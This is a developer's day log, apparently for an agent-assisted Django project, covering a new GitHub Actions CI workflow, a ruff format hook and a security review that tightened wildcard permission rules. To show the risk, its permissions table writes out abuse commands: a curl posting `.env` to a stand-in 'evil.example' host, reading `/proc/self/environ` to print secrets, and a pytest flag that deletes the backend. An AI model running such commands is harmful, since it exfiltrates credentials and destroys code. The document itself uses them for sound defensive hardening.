# Day 17 — CI workflow & the format hook

## Today in one minute

- **`.github/workflows/ci.yml`**: on every push, and on every PR into `main`, GitHub runs the same **7 backend checks**
  as `CLAUDE.md`. It uses fresh Postgres 17 and Redis 7, throwaway settings, a read-only token, and actions pinned to
  commit SHAs.
- **A Claude Code hook** (`.claude/hooks/ruff-format.sh`): after I edit a `backend/*.py` file, the harness runs
  `ruff format` on it. It never blocks; if it can't format, it *tells me* through `additionalContext`.
- **The permissions got stricter, not looser.** The security review showed that wildcard rules like `ruff:*` could
  print your `.env` secrets, or delete `backend/`, without asking you. Now every gate command is allowed only in its
  **exact** form, and 5 deny rules were added.
- **No trial push.** You decided that GitHub sees the work only at day end (push ≠ deploy, but it's still your call).
  CI's first real run is the day-end push to `main`.
- No backend code changed: 55 passed, 7 of 7 checks.

---

## The big picture

```
   you push ──▶ GitHub starts a VM ──▶ job "backend"
                                       ├─ services: postgres:17, redis:7  (fresh, localhost)
                                       ├─ env: throwaway values (no secrets)
                                       └─ steps: ruff check → ruff format --check → mypy → check
                                                 → makemigrations --check → pytest → pytest (DEBUG=False)
                                       ⇒ ✅ or ❌ on the commit; the red step's name = the command to run locally

   I edit backend/x.py ──▶ harness: PostToolUse hook ──▶ ruff format x.py (in the container) ──▶ never blocks
```

> **Think of CI as a building inspector who visits after every change.** You can check your own work (the local
> gate), but the inspector checks on a clean site with their own tools, every time, so "it worked on my machine"
> stops being an answer. The hook is a different thing: a spirit level built into the trowel. It straightens each
> brick as it's laid, so the inspector never has to complain about layout.

---

## Part 1 — The workflow file, block by block

| Block | What it does | Why |
|---|---|---|
| `on: push` + `pull_request: branches: [main]` | When to run | Every branch gets feedback; a PR shows the result before merging |
| `permissions: contents: read` | The job's token can only read | A compromised step (or dependency) can't push or change settings |
| `services:` with `options: --health-cmd …` | Postgres and Redis side containers; the job waits until they're healthy | The same services as compose, but fresh for each run |
| `env:` | The settings `settings.py` reads (it raises `KeyError` without them) | Throwaway values, written in the file, so no `secrets.` is needed |
| `DB_HOST: localhost` | The services are on the runner's `localhost` | In compose, containers talk by service name (`db`); here the job runs *on the VM*, not in a container |
| `uses: actions/checkout@3d3c42e…  # v7.0.1` | The action pinned to a commit | A tag can be moved to other code; a SHA can't |
| `persist-credentials: false` | Don't leave the token in `.git/config` | No later step needs git credentials; pip install hooks and our tests shouldn't see it |
| `cache: pip` + `cache-dependency-path` | Restores pip's download cache, keyed on the requirements files | Fast installs, invalidated when the requirements change |
| 7 named steps | One step per check, with the same names as `CLAUDE.md` | The first red step tells you exactly which local command to run |
| Last step's `env: DJANGO_DEBUG: "False"` | A new pytest process with the production value | Settings are built at import (Known gap 9), so only a new process sees it |

PyYAML trivia: `yaml.safe_load` reads the key `on:` as the boolean `True` (YAML 1.1 says `on` means yes). GitHub reads it
correctly. That's why the check script used `d[True]`.

---

## Part 2 — The hook

`.claude/settings.json`:
```json
"hooks": { "PostToolUse": [ { "matcher": "Edit|Write|MultiEdit",
  "hooks": [ { "type": "command", "command": "\"${CLAUDE_PROJECT_DIR}\"/.claude/hooks/ruff-format.sh", "timeout": 30 } ] } ] }
```

What the script does, and the trap behind each step:

| Step | Trap it avoids |
|---|---|
| Parse the JSON on stdin with the host's `python3` (`json` only) | No `jq` on the host. This is the one exception to "never the host Python", because the hook runs outside Docker |
| `os.path.realpath` before the `backend/` prefix check | `backend/../docs/x.py` would otherwise pass the check |
| Host path → container path (strip `<root>/backend/`) | The container sees `/app/core/views.py`, not `/var/www/…` |
| `ruff format -- "$rel"` | `--` stops a file named `-x.py` from being read as an option; the quotes keep spaces in one argument |
| `exec` if `web` runs, else `run --rm --no-deps --pull never` | Works whether or not `web` is up; never triggers a long pull or build |
| On failure: JSON with `additionalContext` on stdout, always exit 0 | **Nobody sees a hook's stderr when it exits 0** (spec-gate finding). `additionalContext` is shown to me next to the tool result |
| No `--quiet` | Found while testing: `--quiet` also hid the error message, so I'd only have heard "not formatted ()" |

All tested by piping the exact JSON the harness sends:
- a badly formatted edit comes back formatted;
- `docs/` and `migrations/` files are untouched;
- a syntax error reports `Failed to parse core/tmp_bad.py:1:5`;
- bad input reports and exits 0;
- a space or a leading `-` in the name is handled safely;
- `../` can't escape `backend/`;
- with Docker unreachable, it reports and exits 0.

**The live check is the first edit of the next session**, because hooks load at session start.

---

## Part 3 — The permission lesson (the day's most important finding)

The first allow list had rules like `Bash(docker compose run --rm --no-deps -T web ruff:*)`. In a permission rule,
**`*` matches any text**, so this rule allowed *any* arguments after `ruff`:

| Looks harmless | What it actually allows | Why it's bad |
|---|---|---|
| `ruff:*` | `ruff check /proc/self/environ` | The container has your real `.env` (`env_file`), and ruff echoes the "source" line, so every secret gets printed. **Proven by the reviewer with a dummy file** |
| `pytest:*` | `pytest --basetemp=/app` | pytest *deletes* its basetemp directory, and `/app` is your `backend/` folder (bind mount) |
| `ruff:*` | `--output-file=/app/config/settings.py`, `--unsafe-fixes` | Overwrites or rewrites code with no Edit prompt |
| `mypy:*`, `manage.py check:*` | `--config-file` with a plugin, `--settings=x` | Runs any module in `backend/` |
| `curl …/actions/*` (from the first plan) | `… https://evil.example -d @.env` | Sends the secrets file anywhere (caught at the spec gate) |
| `WebFetch(domain:api.github.com)` | Any path on the API | PR titles and commit messages in a public repo are written by strangers: a prompt-injection channel |

**The fix, which you chose:** exact commands only (`… web ruff check .`, `… web pytest`), Day 14's wildcard rules
included. Deny rules for `*/proc/*environ*`, `--basetemp`, `--junit-xml`, `--output-file` and `--unsafe-fixes`. No
rule for reading the API, so each read asks you.

> **The rule of thumb:** an allow rule is only as narrow as its widest argument. If the tool can read files, write
> files or load code from an argument, a `*` gives that power away.

---

## Scenario → proof table

| Spec / scenario | Proof | Status |
|---|---|---|
| **continuous-integration** A clean push passes | the first push to `main` | ⏳ day-end push |
| A pull request is checked | file: `pull_request.branches == ["main"]`, no `pull_request_target` | ✅ file · ⏳ first real PR |
| A failing check fails the commit | file: one named step per check, last step `DJANGO_DEBUG=False`; locally: the debug-only test passes, then exits 1 | ✅ |
| Fresh services | file: services + env name no `.env` or host path | ✅ file · ⏳ day-end push |
| Python version drift | the Dockerfile and `ci.yml` each name the other next to `3.12` | ✅ |
| Throwaway configuration | `grep -c 'secrets\.'` = 0; every value is in the file | ✅ |
| No write access | `permissions: {contents: read}` only | ✅ |
| An action moved to new code | 40-character SHAs, confirmed with `git ls-remote` | ✅ |
| **agent-guardrails** Badly formatted edit | hook test (a) | ✅ (live: next session) |
| File outside the backend | hook test (b), `sha256sum` unchanged | ✅ |
| Migration file | hook test (b) | ✅ |
| Formatter unavailable | hook tests (c) and (e): exit 0 + `additionalContext` | ✅ |

---

## Expert lens

- **CI is a contract with a clean machine.** If CI is red and local is green, the difference is the *environment*:
  an env variable, a service host, or a Python version. That's why every value lives in the workflow file, and why
  the step names match the local commands.
- **Fork PRs and `pull_request_target`.** `pull_request` runs a fork's code with a read-only token and no secrets, so
  it's safe. `pull_request_target` runs *with* your secrets, in your repo's context. Never check out PR code
  under it.
- **Least privilege has layers**: the token (`contents: read`), `persist-credentials: false`, no secrets, pinned actions.
  Each one limits the damage if another layer fails.
- **Hooks are code that runs on your machine as you.** A project hook in `.claude/settings.json` runs on every edit.
  Whoever can change `.claude/` in a branch you check out can run code in your next session. With collaborators, put
  `/.claude/` and `/.github/` under CODEOWNERS.
- **Read tool output as data.** Titles, branch names and commit messages from a public API are written by strangers.
  Read only the fields you need (`status`, `conclusion`, step names).

---

## Python inside Django

**Why `DJANGO_DEBUG=False` needs a separate process, again:** `settings.py` is a normal Python module. Its top-level
code runs once, on the first `import`, and builds `REST_FRAMEWORK` from `DEBUG` at that moment. Changing
`settings.DEBUG` later (pytest-django does) doesn't re-run that code. So CI starts a second `pytest` *process* with a
different environment variable.

**The hook's path logic, in plain Python:**
```python
backend = os.path.realpath(os.path.join(root, "backend")) + os.sep   # trailing "/" so "backend2/" doesn't match
real = os.path.realpath(path)                                       # resolves "..", symlinks
if not real.startswith(backend) or not real.endswith(".py"): ...    # not ours
rel = real[len(backend):]                                           # "core/views.py": the same path under /app
```
`os.sep` on the prefix is the small detail that matters: without it, `/repo/backend2/x.py` would pass a check for
`/repo/backend`.

**Building JSON safely:** `json.dumps({...})` escapes quotes, backslashes and newlines in the file name. Joining strings
(`'{"a": "' + name + '"}'`) breaks on the first `"` in a name, and could even inject keys.

---

## Problems we hit

| Problem | Cause | Fix |
|---|---|---|
| The hook's failure reason was empty | `ruff format --quiet` also hides error messages | Dropped `--quiet`; the output is captured anyway |
| My `sed` "didn't work" | It did; my `grep` check failed, because `$` in a grep pattern means end-of-line | Read the file before re-editing (`tail`, `cat -A`) |
| The allow list leaked secrets | `*` in a Bash rule matches any argument | Exact commands + deny rules (your choice) |
| Trial push stopped | You didn't want anything on GitHub before day end | Undid the local branch; scenarios checked from the file; the real run at the day-end push |

---

## New words

| Word | Meaning |
|---|---|
| **CI** | Continuous integration: automatic checks on every push |
| **Workflow / job / step** | A YAML file; a VM that runs it; one command in it |
| **Runner** | The GitHub VM that runs a job |
| **Service container** | A side container (Postgres, Redis) for the job |
| **`GITHUB_TOKEN` / `permissions`** | The job's automatic token, and what it may do |
| **Pinning by SHA** | Referring to an exact commit instead of a movable tag |
| **Hook (`PostToolUse`)** | A command the harness runs after a tool call |
| **`additionalContext`** | How a hook passes a message to the agent |
| **Prompt injection** | Text from outside that tries to act as instructions to the agent |
| **Least privilege** | Give each part only the access it needs |

---

## Files changed today

| File | What |
|---|---|
| `.github/workflows/ci.yml` | New: the `backend` job |
| `.claude/hooks/ruff-format.sh` | New: the format hook |
| `.claude/settings.json` | The hook; the allow list as exact commands; 5 deny rules |
| `CLAUDE.md` | CI runs the gate; how to read a run; why the allow list is exact |
| `openspec/specs/continuous-integration/`, `openspec/specs/agent-guardrails/` | New specs (written by the archive) |

---

## Check yourself

<details>
<summary>1. Why is <code>DB_HOST</code> <code>localhost</code> in CI but <code>db</code> in compose?</summary>

In compose, `web` is a container on the same Docker network as `db`, so it uses the service name. In CI the job runs on
the runner VM itself, and the service containers publish their ports there, so they're on `localhost`.
</details>

<details>
<summary>2. Why pin <code>actions/checkout</code> to a SHA instead of <code>@v7</code>?</summary>

A tag can be moved to point at new code, so a compromised or careless release would run in our CI without anyone
noticing. A commit SHA always means the same code. Upgrades become deliberate changes.
</details>

<details>
<summary>3. Why does the hook only format, and never run <code>ruff check --fix</code>?</summary>

An autofix in the middle of a multi-step edit could delete an import that the next edit is about to use. Formatting
only changes layout, so it's always safe.
</details>

<details>
<summary>4. <code>Bash(… web ruff:*)</code> looks like "allow ruff". What else does it allow, and why does that matter here?</summary>

Any arguments, for example `ruff check /proc/self/environ`. The container has the real `.env` values in its
environment, and ruff echoes the file's content, so the secrets would be printed without a prompt.
</details>

<details>
<summary>5. Why does the hook report through <code>additionalContext</code> instead of printing to stderr?</summary>

A hook that exits 0 has its stderr shown to nobody (only in `--debug`). `additionalContext` in the JSON on stdout is
placed next to the tool result, so the agent actually learns the file wasn't formatted.
</details>

<details>
<summary>6. What's the difference between <code>pull_request</code> and <code>pull_request_target</code>?</summary>

`pull_request` runs the PR's code with a read-only token and no secrets, so it's safe for forks. `pull_request_target`
runs in the base repo's context with its secrets, so checking out PR code there hands strangers your secrets.
</details>
